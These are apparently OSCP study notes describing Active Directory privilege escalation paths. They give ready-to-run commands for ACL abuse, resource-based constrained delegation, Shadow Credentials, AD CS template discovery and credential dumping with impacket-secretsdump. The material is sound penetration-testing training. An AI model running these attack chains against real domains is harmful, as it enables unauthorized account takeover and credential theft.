---
tags: [oscp, active-directory, privesc, acl, delegation]
aliases: [AD Privilege Escalation, ACL Abuse, RBCD, Shadow Credentials, Privesc Paths]
---

# :LiTrendingUp: Privilege Escalation

Back to [[00 - AD Playbook (Assumed Breach)]]

How you climb from a normal account to a privileged one. In AD this is mostly **abusing a permission (ACL edge)** that BloodHound drew for you. The theory of each edge is in [[AD Objects, Groups and Trusts]]; find the edges with [[06 - BloodHound]].

> [!tip] Always Confirm With BloodHound
> Click the edge in BloodHound and read **Abuse Info - Linux Abuse**. It fills in the exact names for your situation. The commands below are the common ones.

## :LiNetwork: ACL Edge Abuse

| Edge (You Have This Over X) | What It Gets You | Command |
| --- | --- | --- |
| **ForceChangePassword** | Reset X's password | `net rpc password "X" "NewPass1!" -U "$DOMAIN"/"$USER"%"$PASS" -S $DC` |
| **GenericAll / GenericWrite** on a user | Targeted Kerberoast, or reset pw | set SPN then roast ([[02 - Credential Access]]) |
| **AddMember / GenericAll** on a group | Add yourself to it | `net rpc group addmem "GroupName" "$USER" -U "$DOMAIN"/"$USER"%"$PASS" -S $DC` |
| **GenericAll / GenericWrite** on a computer | RBCD or Shadow Credentials takeover | see below |
| **WriteDACL** on the domain | Grant yourself DCSync | `impacket-dacledit` then [[05 - Domain Dominance]] |
| **WriteOwner** on an object | Become owner, then rewrite its DACL | take ownership, then grant GenericAll |

## :LiServer: RBCD (GenericAll/Write On A Computer)

```bash
:: 1. Add a fake computer you control (SAMR avoids LDAPS errors)
impacket-addcomputer -method SAMR -computer-name 'FAKE01$' -computer-pass 'FakePass123!' -dc-ip $DC "$DOMAIN/$USER" -hashes :$NTHASH

:: 2. Allow FAKE01$ to delegate to the target computer
impacket-rbcd -delegate-from 'FAKE01$' -delegate-to 'TARGET$' -action 'write' "$DOMAIN/$USER" -hashes :$NTHASH

:: 3. Get a ticket impersonating Administrator for the target
impacket-getST -spn 'cifs/target.corp.local' -impersonate 'Administrator' "$DOMAIN/FAKE01$:FakePass123!"

:: 4. Use the ticket
export KRB5CCNAME='Administrator@cifs_target.corp.local@CORP.LOCAL.ccache'
impacket-secretsdump -k -no-pass target.corp.local
```

## :LiFingerprint: Shadow Credentials (GenericAll/Write On A Computer Or User)

Needs AD CS / PKINIT in the domain. One command with certipy:

```bash
:: Add a key credential, auth as the target, get its NT hash
certipy shadow auto -u $USER@$DOMAIN -p "$PASS" -account 'TARGET$'
```

## :LiShieldAlert: AD CS (When Normal Paths Dry Up)

```bash
:: Find vulnerable cert templates (ESC1, ESC8, etc.)
certipy find -u $USER@$DOMAIN -p "$PASS" -dc-ip $DC -vulnerable -stdout
```

If it flags **ESC1**, certipy can mint a cert for a Domain Admin and hand you their hash. Do not rabbit-hole here - try credential reuse first.

## :LiMonitorCog: Local PrivEsc On A Windows Host

When you have a shell but only as a normal user on the box:

```powershell
:: Check your privileges
whoami /priv

whoami /groups
```

- **SeImpersonatePrivilege** present: Potato attack to SYSTEM (PrintSpoofer / GodPotato) #important
- Run **winPEAS** for a full sweep
- Check services, scheduled tasks, AlwaysInstallElevated, unquoted paths

## :LiRepeat: Next

- Gained a new account: re-run [[01 - AD Enumeration]] and the sweep
- Controlling a DA-equivalent or DCSync rights: [[05 - Domain Dominance]]
